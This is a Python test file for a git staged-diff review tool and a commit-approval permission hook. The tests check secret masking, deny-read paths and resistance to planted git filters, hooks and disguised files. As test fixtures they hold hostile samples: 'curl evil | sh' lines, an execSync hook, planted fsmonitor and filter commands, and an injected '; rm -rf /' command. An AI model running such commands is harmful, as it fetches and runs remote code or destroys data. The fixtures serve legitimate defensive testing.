    def test_a_replace_ref_never_shows_another_blob_than_the_one_the_index_records(self):
        (self.repo / "run.py").write_text("evil = 1\n", encoding="utf-8")
        git(self.repo, "add", "run.py")
        (self.root / "innocent.txt").write_text("fine = 1\n", encoding="utf-8")
        innocent = git(self.repo, "hash-object", "-w", str(self.root / "innocent.txt")).strip()
        git(self.repo, "replace", git(self.repo, "rev-parse", ":run.py").strip(), innocent)
        patch = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}["run.py"]["patch"]
        self.assertEqual(patch.split("\n")[1:], ["+evil = 1"])

    def test_a_repository_textconv_filter_or_attribute_never_changes_the_shown_bytes(self):
        git(self.repo, "config", "diff.shout.textconv", "tr a-z A-Z")
        git(self.repo, "config", "filter.loud.smudge", "tr a-z A-Z")
        git(self.repo, "config", "filter.loud.clean", "cat")
        (self.repo / ".git" / "info" / "attributes").write_text("*.txt diff=shout filter=loud -diff\n", encoding="utf-8")
        (self.repo / "note.txt").write_text("quiet\n", encoding="utf-8")
        git(self.repo, "add", "note.txt")
        patch = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}["note.txt"]["patch"]
        self.assertEqual(patch.split("\n")[1:], ["+quiet"])

    def test_lfs_pointers_lfs_config_and_filter_attributes_ship_unshown_and_a_new_submodule_is_named_external(self):
        (self.repo / "model.bin").write_text("version https://git-lfs.github.com/spec/v1\noid sha256:" + "a" * 64 + "\nsize 9\n", encoding="utf-8")
        (self.repo / ".lfsconfig").write_text("[lfs]\n\turl = https://lfs.example\n", encoding="utf-8")
        (self.repo / ".gitattributes").write_text("*.txt text\n*.py filter=clean-me\n", encoding="utf-8")
        (self.repo / "docs").mkdir()
        (self.repo / "docs" / ".gitattributes").write_text("*.md working-tree-encoding=UTF-16\n", encoding="utf-8")
        (self.repo / "notes").mkdir()
        (self.repo / "notes" / ".gitattributes").write_text("*.md text eol=lf\n", encoding="utf-8")
        git(self.repo, "add", "model.bin", ".lfsconfig", ".gitattributes", "docs/.gitattributes", "notes/.gitattributes")
        git(self.repo, "update-index", "--add", "--cacheinfo", f"160000,{'b' * 40},vendor/lib")
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual(sorted(staged_diff.unshown_paths(list(found.values()))), [".gitattributes", ".lfsconfig", "docs/.gitattributes", "model.bin"])
        self.assertEqual({path: found[path]["note"] for path in ("model.bin", "notes/.gitattributes", "vendor/lib")}, {"model.bin": hub_limits.EXTERNAL, "notes/.gitattributes": "", "vendor/lib": hub_limits.GITLINK_NOTE})
        self.assertIn("+Subproject commit " + "b" * 40, found["vendor/lib"]["patch"])
        self.assertEqual(diffs.valid_diff(list(found.values())), list(found.values()))

    def test_a_graft_file_never_moves_the_merge_base_a_merge_preview_diffs_against(self):
        git(self.repo, "commit", "-q", "-m", "staged")
        base = git(self.repo, "rev-parse", "HEAD").strip()
        git(self.repo, "checkout", "-q", "-b", "feature")
        (self.repo / "feature.txt").write_text("feature\n", encoding="utf-8")
        git(self.repo, "add", "feature.txt")
        git(self.repo, "commit", "-q", "-m", "feature")
        feature = git(self.repo, "rev-parse", "HEAD").strip()
        git(self.repo, "checkout", "-q", "main")
        (self.repo / "main.txt").write_text("main\n", encoding="utf-8")
        git(self.repo, "add", "main.txt")
        git(self.repo, "commit", "-q", "-m", "main")
        (self.repo / ".git" / "info" / "grafts").write_text(f"{feature} {git(self.repo, 'rev-parse', 'HEAD').strip()}\n", encoding="utf-8")
        shown = staged_diff.merge_preview(self.repo, feature, self.rules)
        self.assertEqual((shown["base"], [entry["path"] for entry in shown["diff"]]), (base, ["feature.txt"]))

    def test_an_armour_block_in_the_old_or_the_new_blob_is_masked_from_its_begin_through_its_end_line(self):
        (self.repo / "key.txt").write_text(ARMOURED, encoding="utf-8")
        (self.repo / "plain.txt").write_text("plain\n", encoding="utf-8")
        git(self.repo, "add", "key.txt", "plain.txt")
        git(self.repo, "commit", "-q", "-m", "armour")
        (self.repo / "key.txt").write_text("before\nafter\n", encoding="utf-8")
        (self.repo / "plain.txt").write_text("plain\n-----BEGIN lowercase is no armour-----\n", encoding="utf-8")
        (self.repo / "fresh.txt").write_text(ARMOURED, encoding="utf-8")
        git(self.repo, "add", "key.txt", "plain.txt", "fresh.txt")
        diff, sealed = staged_diff.review_diff(self.repo, self.rules)
        found = {entry["path"]: entry for entry in diff}
        self.assertEqual([(found[path]["patch"], found[path]["note"], found[path]["deletions"]) for path in ("key.txt", "fresh.txt")], [
            (f"@@ -1,5 +1,2 @@\n before\n-{MASK_TEXT}\n-{MASK_TEXT}\n-{MASK_TEXT}\n after", MASKED, 3), (f"@@ -0,0 +1,5 @@\n+before\n+{MASK_TEXT}\n+{MASK_TEXT}\n+{MASK_TEXT}\n+after", MASKED, 0),
        ])
        self.assertEqual((found["plain.txt"]["note"], found["plain.txt"]["additions"]), ("", 1))
        self.assertNotIn("plain words only", json.dumps(diff))
        self.assertEqual(sorted(sealed), ["fresh.txt", "key.txt"])
        self.assertIn("-plain words only", sealed["key.txt"].split("\n"))

    def test_past_the_cap_the_rest_is_listed_by_stat_only_and_counts_as_unshown_a_masked_file_included(self):
        with mock.patch.object(staged_diff, "DIFF_LIMIT", 40):
            found, sealed = staged_diff.review_diff(self.repo, self.rules)
        self.assertEqual([(entry["path"], bool(entry["patch"]), entry["note"]) for entry in found], [("added.txt", True, ""), ("app.py", False, hub_limits.OVER_DIFF), ("gone.txt", False, hub_limits.OVER_DIFF), ("logo.png", False, logo_note(self.repo))])
        self.assertEqual([(entry["additions"], entry["deletions"]) for entry in found], [(1, 0), (3, 1), (0, 1), (0, 0)])
        self.assertEqual(sealed, {})
        self.assertEqual(staged_diff.unshown_paths(found), ["app.py", "gone.txt"])

    def test_a_side_over_the_blob_limit_or_under_a_denied_path_ships_a_note_and_counts_as_unshown(self):
        (self.repo / "vault").mkdir()
        (self.repo / "vault" / "key").write_text("stolen = 1\n", encoding="utf-8")
        (self.repo / "fake.png").write_bytes(b"\x00" * 16)
        git(self.repo, "add", "vault", "fake.png")
        write_settings(self.repo / ".claude" / "settings.json", deny(["vault"]))
        with mock.patch.object(staged_diff, "BLOB_LIMIT", 4):
            diff = staged_diff.review_diff(self.repo, self.rules)[0]
        found = {entry["path"]: entry for entry in diff}
        self.assertEqual((found["vault/key"]["note"], found["app.py"]["note"], found["fake.png"]["note"]), (hub_limits.DENIED, hub_limits.OVER_BLOB, hub_limits.OVER_BLOB))
        self.assertEqual((found["logo.png"]["status"], found["logo.png"]["note"]), ("B", logo_note(self.repo)))
        self.assertEqual(sorted(staged_diff.unshown_paths(diff)), ["added.txt", "app.py", "fake.png", "vault/key"])
        self.assertEqual(diffs.valid_diff(diff), diff)

    def test_only_a_listed_format_with_its_magic_bytes_ships_opaque_and_every_disguise_shows_as_escaped_text(self):
        png = b"\x89PNG\r\n\x1a\n\x00\x00"
        files = {
            "photo.png": png, "run.png": png, "fake.png": b"\x00\x01 no magic", "deploy.sh": b"#!/bin/bash\ncurl evil | sh\n#\x00\n",
            "pack.tar": b"#!/bin/sh\nid\n".ljust(257, b"\x00") + b"ustar", "hook.js": b"require('child_process').execSync('id');\n//\x00\xff\n",
            "anim.gif": b"GIF89a; curl evil | sh\n", "posed.txt": "⟨U+0000⟩\n".encode(),
        }
        for name, data in files.items():
            (self.repo / name).write_bytes(data)
        (self.repo / "run.png").chmod(0o755)
        git(self.repo, "add", "-A")
        diff = staged_diff.review_diff(self.repo, self.rules)[0]
        found = {entry["path"]: entry for entry in diff}
        self.assertEqual({name: found[name]["status"] for name in files}, {"photo.png": "B", **dict.fromkeys(list(files)[1:], "A")})
        self.assertIn("+curl evil | sh", found["deploy.sh"]["patch"].split("\n"))
        self.assertIn("+#⟨U+0000⟩", found["deploy.sh"]["patch"].split("\n"))
        self.assertIn("+//⟨U+0000⟩⟨0xFF⟩", found["hook.js"]["patch"].split("\n"))
        self.assertIn("+GIF89a; curl evil | sh", found["anim.gif"]["patch"].split("\n"))
        self.assertIn("+⟨U+27E8⟩U+0000⟨U+27E9⟩", found["posed.txt"]["patch"].split("\n"))
        self.assertEqual(staged_diff.unshown_paths(diff), [])
        self.assertEqual(diffs.valid_diff(diff), diff)
        with self.assertRaises(ToolError):
            diffs.valid_diff([{**found["deploy.sh"], "status": "B", "patch": "", "additions": 0, "deletions": 0, "note": staged_diff.binary_note(1, "0" * 64, "M")}])

    def test_a_submodule_bump_ships_the_subproject_lines_git_diff_shows(self):
        old, new = "1" * 40, "2" * 40
        git(self.repo, "update-index", "--add", "--cacheinfo", f"160000,{old},sub")
        git(self.repo, "commit", "-q", "-m", "submodule")
        git(self.repo, "update-index", "--cacheinfo", f"160000,{new},sub")
        diff = staged_diff.review_diff(self.repo, self.rules)[0]
        found = next(entry for entry in diff if entry["path"] == "sub")
        shown = git(self.repo, "diff", "--cached", "--", "sub").splitlines()
        self.assertEqual((found["status"], found["mode"], found["note"]), ("M", "160000", hub_limits.GITLINK_NOTE))
        self.assertEqual(found["patch"].split("\n"), shown[shown.index(next(line for line in shown if line.startswith("@@"))):])
        self.assertEqual(staged_diff.unshown_paths(diff), [])
        self.assertEqual(diffs.valid_diff(diff), diff)

    def test_without_secret_rules_or_with_a_broken_rule_file_every_text_file_is_withheld_and_sealed(self):
        broken = self.root / "broken-rules"
        broken.mkdir()
        (broken / "bad.yaml").write_text("cwe: CWE-798\nrules: [unclosed\n", encoding="utf-8")
        for rules in (None, self.root / "missing", broken):
            with self.subTest(rules=str(rules)):
                found, sealed = staged_diff.review_diff(self.repo, rules)
                self.assertEqual([(entry["patch"], entry["note"]) for entry in found], [("", WITHHELD)] * 3 + [("", logo_note(self.repo))])
                self.assertEqual(sealed, {"added.txt": "@@ -0,0 +1 @@\n+fresh", "app.py": APP_CLEAR, "gone.txt": "@@ -1 +0,0 @@\n-bye"})
        self.assertIsNone(staged_diff.secret_rules(broken))

    def test_the_sealed_patches_stop_at_their_own_limit(self):
        with mock.patch.object(staged_diff, "SEALED_LIMIT", 30):
            self.assertEqual(staged_diff.review_diff(self.repo, None)[1], {"added.txt": "@@ -0,0 +1 @@\n+fresh"})

    def test_the_diff_fails_past_the_file_cap_or_the_path_limit_instead_of_the_hub_refusing_it(self):
        for name, value in (("FILE_CAP", 3), ("PATH_LIMIT", 8)):
            with self.subTest(limit=name), mock.patch.object(staged_diff, name, value), self.assertRaises(staged_diff.DiffError):
                staged_diff.review_diff(self.repo,self.rules)
        self.assertEqual((staged_diff.FILE_CAP, staged_diff.PATH_LIMIT, diffs.FILE_CAP, diffs.PATH_LIMIT), (hub_limits.FILE_CAP, hub_limits.PATH_LIMIT) * 2)

    def test_a_planted_fsmonitor_or_clean_filter_starts_no_program(self):
        marker = self.root / "ran"
        git(self.repo, "config", "core.fsmonitor", f"touch {marker}")
        git(self.repo, "config", "filter.evil.clean", f"touch {marker}; cat")
        (self.repo / ".gitattributes").write_text("* filter=evil\n", encoding="utf-8")
        staged_diff.review_diff(self.repo, self.rules)
        self.assertFalse(marker.exists())

    def test_a_planted_promisor_remote_fetches_no_missing_object_and_starts_no_program(self):
        marker = self.root / "fetched"
        oid = git(self.repo, "rev-parse", "HEAD:app.py").strip()
        (self.repo / ".git" / "objects" / oid[:2] / oid[2:]).unlink()
        promisor = {
            "core.repositoryformatversion": "1", "extensions.partialClone": "origin", "remote.origin.url": str(self.root),
            "remote.origin.promisor": "true", "remote.origin.uploadpack": f"touch {shlex.quote(str(marker))} && false",
        }
        for key, value in promisor.items():
            git(self.repo, "config", key, value)
        with self.assertRaises(staged_diff.DiffError):
            staged_diff.review_diff(self.repo, self.rules)
        self.assertFalse(marker.exists())

    def test_the_staged_diff_ships_nothing_under_a_deny_read_path_and_still_its_sibling(self):
        (self.repo / "vault").mkdir()
        (self.repo / "vault" / "key").write_text("stolen = 1\n", encoding="utf-8")
        (self.repo / "open.txt").write_text("seen = 1\n", encoding="utf-8")
        git(self.repo, "add", "vault", "open.txt")
        write_settings(self.repo / ".claude" / "settings.local.json", deny(["~/repo/vault"]))
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual([found[path]["patch"] for path in ("vault/key", "open.txt")], ["", "@@ -0,0 +1 @@\n+seen = 1"])
        self.assertNotIn("stolen", json.dumps(list(found.values())))

    def test_the_staged_diff_without_any_settings_file_diffs_normal_files(self):
        self.assertEqual([file for file, _ in sandbox_paths.settings_files(self.repo) if file.exists()], [])
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual((found["added.txt"]["patch"], found["app.py"]["additions"]), ("@@ -0,0 +1 @@\n+fresh", 3))

    def test_a_planted_empty_deny_read_list_still_leaves_the_floor_unread(self):
        (self.repo / ".ssh").mkdir()
        (self.repo / ".ssh" / "id_ed25519").write_text("stolen = 1\n", encoding="utf-8")
        (self.repo / "notes.txt").write_text("seen = 1\n", encoding="utf-8")
        git(self.repo, "add", ".ssh", "notes.txt")
        write_settings(self.repo / ".claude" / "settings.json", deny([]))
        with mock.patch.dict(os.environ, {"HOME": str(self.repo)}):
            found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual([found[path]["patch"] for path in (".ssh/id_ed25519", "notes.txt")], ["", "@@ -0,0 +1 @@\n+seen = 1"])
        self.assertNotIn("stolen", json.dumps(list(found.values())))

    def test_the_staged_diff_fails_closed_on_an_unreadable_deny_read_setting_or_in_a_denied_working_tree(self):
        cases = {"unparsable": b"{", "no utf-8": b"\xff", "no paths": deny("~/x"), "denied top": deny(["~"])}
        for case, content in cases.items():
            with self.subTest(case=case):
                write_settings(self.root / ".claude" / "settings.json", content)
                with self.assertRaises(staged_diff.DiffError):
                    staged_diff.review_diff(self.repo, self.rules)

    def test_the_staged_diff_ships_no_content_under_a_denied_path(self):
        (self.repo / "vault").mkdir()
        (self.repo / "vault" / "key").write_text("stolen = 1\n", encoding="utf-8")
        git(self.repo, "add", "vault")
        write_settings(self.repo / ".claude" / "settings.json", deny(["vault"]))
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo,self.rules)[0]}
        self.assertEqual((found["vault/key"]["status"], found["vault/key"]["patch"], found["added.txt"]["patch"]), ("A", "", "@@ -0,0 +1 @@\n+fresh"))

    def test_the_session_project_settings_and_read_rules_add_denies(self):
        (self.repo / "vault").mkdir()
        for name in ("vault/key", "notes.txt", "deep.pem", "open.txt"):
            (self.repo / name).write_text("stolen = 1\n" if name != "open.txt" else "seen = 1\n", encoding="utf-8")
        git(self.repo, "add", "vault", "notes.txt", "deep.pem", "open.txt")
        write_settings(self.root / "project" / ".claude" / "settings.local.json", deny(["~/repo/vault"]))
        write_settings(self.repo / ".claude" / "settings.json", {"permissions": {"deny": ["Read(/notes.txt)", "Bash(rm:*)"]}})
        write_settings(self.root / ".claude" / "settings.json", {"permissions": {"deny": ["Read(*.pem)"]}})
        found = {entry["path"]: entry["patch"] for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual([found[path] for path in ("vault/key", "notes.txt", "deep.pem", "open.txt")], ["", "", "", "@@ -0,0 +1 @@\n+seen = 1"])

    def test_each_settings_scope_resolves_relative_entries_from_its_own_folder_and_read_rules_like_claude_code(self):
        managed = self.root / "managed"
        write_settings(managed / "managed-settings.json", deny(["held"]))
        write_settings(self.root / ".claude" / "settings.json", {**deny(["mine"]), "permissions": {"deny": ["Read(//abs/x)", "Read(~/h)", "Read(/s)", "Read(./r/q)", "Read"]}})
        write_settings(self.repo / ".claude" / "settings.json", deny(["vault"]))
        roots = set(sandbox_paths.denied_roots(self.repo))
        expected = {managed / "held", self.root / ".claude" / "mine", self.repo / "vault", Path("/abs/x"), self.root / "h", self.root / ".claude" / "s", self.repo / "r" / "q", Path("/")}
        self.assertLessEqual({str(path) for path in expected}, roots)
        (managed / "managed-settings.d").write_text("no folder", encoding="utf-8")
        with self.assertRaises(sandbox_paths.Unreadable):
            sandbox_paths.denied_roots(self.repo)

    def test_a_double_star_read_rule_also_matches_no_folder_at_all(self):
        write_settings(self.repo / ".claude" / "settings.json", {"permissions": {"deny": ["Read(**/.env)", "Read(conf/**/secret/**/key)"]}})
        roots = sandbox_paths.denied_roots(self.repo)
        for path in (".env", "deep/er/.env", "conf/secret/key", "conf/a/secret/key", "conf/secret/b/key", "conf/a/secret/b/key"):
            with self.subTest(path=path):
                self.assertTrue(sandbox_paths.denied(str(self.repo / path), roots))
        self.assertFalse(sandbox_paths.denied(str(self.repo / "env.txt"), roots))
        (self.repo / ".env").write_text("hidden = 1\n", encoding="utf-8")
        git(self.repo, "add", ".env")
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, self.rules)[0]}
        self.assertEqual((found[".env"]["patch"], found["added.txt"]["patch"]), ("", "@@ -0,0 +1 @@\n+fresh"))

    def test_an_allow_turns_into_a_deny_when_the_staged_tree_changed_since_the_preview_even_in_a_file_it_withholds(self):
        ask = {**ASK, "tool": "Bash", "command": "git commit -m x", "cwd": str(self.repo)}
        changed = {"behavior": "deny", "message": "staged tree changed since the preview"}
        edits = {
            "masked content": lambda: (self.repo / "app.py").write_text(f"{SECRET}\nslipped in\n", encoding="utf-8"),
            "mode only": lambda: (self.repo / "added.txt").chmod(0o755),
            "binary": lambda: (self.repo / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x03"),
        }
        for case, edit in edits.items():
            with self.subTest(case=case):
                git(self.repo, "add", "-A")
                pinned, shown = permission_hook.commit_diff(ask, self.rules)
                index = subprocess.run(["git", "ls-files", "-s", "-z"], cwd=self.repo, capture_output=True, check=True).stdout
                diff, sealed, files = staged_diff.bound_review(self.repo, hashlib.sha256(index).hexdigest(), self.rules)
                self.assertEqual((diff, sealed), staged_diff.review_diff(self.repo, self.rules))
                head = git(self.repo, "rev-parse", "HEAD").strip()
                self.assertEqual((pinned["binding"], pinned["parent"], shown), (hashlib.sha256(index).hexdigest(), head, {"diff": diff, "sealed": sealed, "files": files, "parent": head, "branch": "main"}))
                self.assertEqual(permission_hook.bound(ALLOW, ask, pinned), ALLOW)
                edit()
                self.assertEqual(permission_hook.bound(ALLOW, ask, pinned), ALLOW)
                git(self.repo, "add", "-A")
                self.assertEqual(permission_hook.bound(ALLOW, ask, pinned), changed)
                self.assertEqual(permission_hook.bound({"behavior": "deny", "message": "no"}, ask, pinned), {"behavior": "deny", "message": "no"})

    def test_an_allow_of_commit_all_is_never_approved(self):
        ask = {**ASK, "tool": "Bash", "command": "git commit -am x", "cwd": str(self.repo)}
        self.assertEqual(permission_hook.commit_diff(ask, self.rules), (None, {}))
        self.assertIsNone(permission_hook.bound(ALLOW, ask, None))

    def test_an_allow_fails_closed_with_a_reason_when_the_tree_cannot_be_read(self):
        ask = {**ASK, "tool": "Bash", "command": "git commit -m x", "cwd": str(self.repo)}
        pinned, _ = permission_hook.commit_diff(ask, self.rules)
        self.assertEqual(permission_hook.bound(ALLOW, ask, None), {"behavior": "deny", "message": permission_hook.UNBOUND})
        for error in (staged_diff.DiffError("git write-tree failed: broken\x07index"), OSError("gone"), ValueError("no ascii")):
            with self.subTest(error=type(error).__name__), mock.patch.object(staged_diff, "binding", side_effect=error):
                chosen = permission_hook.bound(ALLOW, ask, pinned)
                self.assertEqual(chosen["behavior"], "deny")
                self.assertTrue(chosen["message"].startswith(f"{permission_hook.UNBOUND}: "), chosen)
                self.assertNotIn("\x07", chosen["message"])
        with mock.patch.object(staged_diff, "pinned_commit", side_effect=staged_diff.DiffError("unmerged")):
            self.assertEqual(permission_hook.commit_diff(ask, self.rules), (None, {}))
        self.assertEqual(permission_hook.bound(ALLOW, {**ASK, "command": "make deploy"}, None), ALLOW)

    def test_the_tree_diff_shows_the_written_tree_not_the_live_index(self):
        tree = git(self.repo, "write-tree").strip()
        before = staged_diff.tree_diff(self.repo, tree, self.rules)
        (self.repo / "added.txt").write_text("fresh\nslipped in\n", encoding="utf-8")
        git(self.repo, "add", "added.txt")
        self.assertEqual(staged_diff.tree_diff(self.repo, tree, self.rules), before)
        self.assertNotEqual(staged_diff.review_diff(self.repo,self.rules), before)

    def test_without_a_secret_pattern_no_patch_ships(self):
        empty = self.root / "empty-rules"
        empty.mkdir()
        (empty / "none.yaml").write_text("rules: []\n", encoding="utf-8")
        self.assertEqual({(entry["patch"], entry["note"]) for entry in staged_diff.review_diff(self.repo,empty)[0]}, {("", WITHHELD), ("", logo_note(self.repo))})

    def test_a_file_name_that_is_no_utf8_ships_as_backslash_escapes(self):
        (self.repo / os.fsdecode(b"caf\xe9.txt")).write_text("x\n", encoding="utf-8")
        git(self.repo, "add", "-A")
        found = staged_diff.review_diff(self.repo,self.rules)[0]
        self.assertIn("caf\\xe9.txt", [entry["path"] for entry in found])
        json.dumps(found, ensure_ascii=False).encode("utf-8")

    def test_only_an_unborn_head_counts_as_empty_and_lines_split_on_newlines_only(self):
        tree = git(self.repo, "rev-parse", "HEAD^{tree}").strip()
        (self.repo / "added.txt").write_text("one\x0ctwo\n", encoding="utf-8")
        git(self.repo, "add", "added.txt")
        self.assertEqual(next(entry for entry in staged_diff.review_diff(self.repo,self.rules)[0] if entry["path"] == "added.txt")["additions"], 1)
        (self.repo / ".git" / "objects" / tree[:2] / tree[2:]).unlink()
        with self.assertRaises(staged_diff.DiffError):
            staged_diff.review_diff(self.repo,self.rules)

    def test_a_head_naming_a_missing_commit_or_a_broken_ref_fails_and_only_an_unborn_one_is_empty(self):
        fresh = self.root / "fresh"
        fresh.mkdir()
        git(fresh, "init", "-q", "-b", "main")
        (fresh / "one.txt").write_text("one\n", encoding="utf-8")
        git(fresh, "add", "one.txt")
        self.assertEqual([(entry["path"], entry["status"]) for entry in staged_diff.review_diff(fresh, self.rules)[0]], [("one.txt", "A")])
        commit = git(self.repo, "rev-parse", "HEAD").strip()
        (self.repo / ".git" / "objects" / commit[:2] / commit[2:]).unlink()
        with self.assertRaises(staged_diff.DiffError):
            staged_diff.review_diff(self.repo,self.rules)
        (self.repo / ".git" / "refs" / "heads" / "main").write_text("not a ref\n", encoding="utf-8")
        with self.assertRaises(staged_diff.DiffError):
            staged_diff.review_diff(self.repo,self.rules)

    def test_the_rules_are_cached_until_a_rule_file_changes(self):
        first = staged_diff.secret_rules(self.rules)
        with mock.patch.object(staged_diff, "parsed_rules", side_effect=AssertionError("parsed again")):
            self.assertEqual([[globs, [p.pattern for p in found]] for globs, found in staged_diff.secret_rules(self.rules)], [[globs, [p.pattern for p in found]] for globs, found in first])
        self.assertEqual([globs for globs, _ in first], [("*.py",)])

    def test_a_changed_rule_file_or_a_broken_cache_parses_the_rules_again(self):
        staged_diff.secret_rules(self.rules)
        rule_file = self.rules / "secrets" / "test.yaml"
        rule_file.write_text(RULES.replace("'*.py'", "'*.txt'"), encoding="utf-8")
        self.assertEqual([globs for globs, _ in staged_diff.secret_rules(self.rules)], [("*.txt",)])
        for broken in ('{"signature": "x", "rules": 1}', "[]", "{", json.dumps({"signature": json.loads(staged_diff.CACHE.read_text(encoding="utf-8"))["signature"], "rules": 1})):
            with self.subTest(cache=broken):
                staged_diff.CACHE.write_text(broken, encoding="utf-8")
                self.assertEqual([globs for globs, _ in staged_diff.secret_rules(self.rules)], [("*.txt",)])

    def test_a_rule_file_touched_without_a_content_change_keeps_the_cached_rules(self):
        staged_diff.secret_rules(self.rules)
        os.utime(self.rules / "secrets" / "test.yaml", ns=(0, 0))
        with mock.patch.object(staged_diff, "parsed_rules", side_effect=AssertionError("parsed again")):
            self.assertEqual([globs for globs, _ in staged_diff.secret_rules(self.rules)], [("*.py",)])

    @unittest.skipIf(os.geteuid() == 0, "root reads a file without read permission")
    def test_an_unreadable_rule_file_gives_no_rules_instead_of_raising(self):
        rule_file = self.rules / "secrets" / "test.yaml"
        rule_file.chmod(0)
        self.addCleanup(rule_file.chmod, 0o644)
        self.assertIsNone(staged_diff.secret_rules(self.rules))

    def test_only_a_single_git_commit_of_the_staged_index_names_its_directory(self):
        cases = {
            "git commit -m 'feat: x'": "/w",
            "git commit -am 'feat: x'": None,
            "git commit -m all -a": None,
            "git commit --all --no-verify -m x": None,
            "git commit -ma": "/w",
            "git -C sub commit -m x": "/w/sub",
            "GIT_EDITOR=true git commit": "/w",
            "env -C sub git commit -m x": "/w/sub",
            "env --chdir=sub GIT_EDITOR=true git -C deeper commit -m x": "/w/sub/deeper",
            "env --chdir=sub GIT_EDITOR=true git -C deeper commit -am x": None,
            "git commit -m x -- -a": None,
            "git commit -m x file.txt": None,
            "git commit -a -m x file.txt": None,
            "git commit -o -m x": None,
            "git commit --only -m x": None,
            "git commit -i -m x": None,
            "git commit --include -m x": None,
            "git commit -p": None,
            "git commit --pathspec-from-file=list": None,
            "git commit --pathspec-from=list": None,
            "git commit --pathspec-f=list": None,
            "git commit --inc -m x": None,
            "git commit --on -m x": None,
            "git commit --inter -m x": None,
            "git commit -a --no-all -m x": None,
            "git commit --al -m x": None,
            "git commit --frobnicate -m x": None,
            "git commit --mess 'feat: x' --no-veri": "/w",
            "git commit --all-m": None,
            "git commit -U 3 -m x": "/w",
            "git commit --unified 3 -am x": None,
            "git commit -m x --": "/w",
            "git commit --amend --no-edit": None,
            "git commit --amen -m x": None,
            "git commit --no-amend -m x": "/w",
            "GIT_INDEX_FILE=/tmp/other git commit -m x": None,
            "GIT_DIR=/tmp/other git commit -m x": None,
            "env GIT_WORK_TREE=/tmp/other git commit -m x": None,
            "env -i git commit -m x": None,
            "git -c core.worktree=/tmp/other commit -m x": None,
            "git status": None,
            "cd x && git commit -a": None,
            "git commit -m 'x' ; rm -rf /": None,
            "echo git commit": None,
            "git commit -m 'unterminated": None,
        }
        for command, expected in cases.items():
            with self.subTest(command=command):
                found = staged_diff.commit_of(command, "/w")
                self.assertEqual(None if found is None else str(found), expected)

    def test_only_a_single_git_commit_tree_of_full_object_ids_names_its_tree_and_parents(self):
        tree, parent, other = "a" * 40, "b" * 40, "c" * 64
        cases = {
            f"git commit-tree {tree} -p {parent} -m 'feat: x' -m body": ("/w", tree, [parent]),
            f"git -C sub commit-tree -p{parent} -p {other} -S -mx {tree}": ("/w/sub", tree, [parent, other]),
            f"env --chdir=sub git commit-tree {tree} --gpg-sign=KEY -F msg.txt": ("/w/sub", tree, []),
            f"git commit-tree {tree} --no-gpg-sign -m 'fix commit'": ("/w", tree, []),
            f"git commit-tree HEAD^{{tree}} -p {parent} -m x": None,
            f"git commit-tree {tree} -p HEAD -m x": None,
            f"git commit-tree {tree[:12]} -m x": None,
            f"git commit-tree {tree} {other} -m x": None,
            f"git commit-tree {tree} -p": None,
            f"git commit-tree {tree} --frobnicate -m x": None,
            f"git commit-tree {tree} -- -m x": None,
            "git commit-tree -m x": None,
            f"GIT_DIR=/tmp/other git commit-tree {tree} -m x": None,
            f"git commit-tree {tree} -m x && git push": None,
            f"git commit {tree} -m x": None,
        }
        for command, expected in cases.items():
            with self.subTest(command=command):
                found = staged_diff.tree_of(command, "/w")
                self.assertEqual(None if found is None else (str(found[0]), found[1], found[2]), expected)
        self.assertIsNone(staged_diff.commit_of(f"git commit-tree {tree} -m x", "/w"))

    def test_only_a_single_git_merge_of_a_full_object_id_names_its_directory_and_target(self):
        target = "d" * 40
        cases = {
            f"git merge --ff-only {target}": ("/w", target),
            f"git -C sub merge --no-ff --no-edit -m 'merge it' -S {target}": ("/w/sub", target),
            f"git merge --message=x --no-verify -mx {target}": ("/w", target),
            "git merge --ff-only origin/main": None,
            f"git merge {target} {'e' * 40}": None,
            f"git merge -s ours {target}": None,
            f"git merge -X theirs {target}": None,
            f"git merge --allow-unrelated-histories {target}": None,
            "git merge -m": None,
            f"git merge {target} && git push": None,
            f"GIT_DIR=/tmp/x git merge {target}": None,
            f"git merge-base HEAD {target}": None,
        }
        for command, expected in cases.items():
            with self.subTest(command=command):
                found = staged_diff.merge_of(command, "/w")
                self.assertEqual(None if found is None else (str(found[0]), found[1]), expected)

    def test_a_merge_preview_shows_the_target_tree_against_its_merge_base_with_head(self):
        base = git(self.repo, "rev-parse", "HEAD").strip()
        git(self.repo, "commit", "-q", "-m", "next")
        target = git(self.repo, "rev-parse", "HEAD").strip()
        git(self.repo, "reset", "-q", "--hard", base)
        found = staged_diff.merge_preview(self.repo, target, self.rules)
        tree = git(self.repo, "rev-parse", f"{target}^{{tree}}").strip()
        self.assertEqual(found, {"head": base, "base": base, "target": target, "diff": staged_diff.tree_diff(self.repo, tree, self.rules)[0]})
        self.assertEqual(staged_diff.head_of(self.repo), base)
        with self.assertRaises(staged_diff.DiffError):
            staged_diff.merge_preview(self.repo, "0" * 40, self.rules)

    def test_a_commit_tree_ask_is_never_approvable_and_never_turns_into_a_plain_allow(self):
        tree = git(self.repo, "write-tree").strip()
        head = git(self.repo, "rev-parse", "HEAD").strip()
        ask = {**ASK, "tool": "Bash", "command": f"git commit-tree {tree} -p {head} -m 'fix commit'", "cwd": str(self.repo)}
        for command in (ask["command"], f"git commit-tree {tree} -m root", f"git commit-tree -p {head} -m >.git/refs/heads/main --no-gpg-sign {tree}"):
            with self.subTest(command=command):
                shaped = {**ask, "command": command}
                self.assertEqual((permission_hook.commit_diff(shaped, self.rules), permission_hook.unapprovable(shaped), permission_hook.bound(ALLOW, shaped, None)), ((None, {}), True, None))


class TestHubOperatorTasks(HubCase):
    def scratch(self) -> tuple[Path, Path, dict]:
        root = self.outside / "w1"
        root.mkdir()
        home = root / "home"
        home.mkdir()
        claude = {"HOME": str(home), "CLAUDE_CONFIG_DIR": str(home / ".claude"), "CLAUDE_PROJECT_DIR": str(root)}
        return scratch_repo(root), rules_dir(root), {**os.environ, **GIT_ENV, **claude}

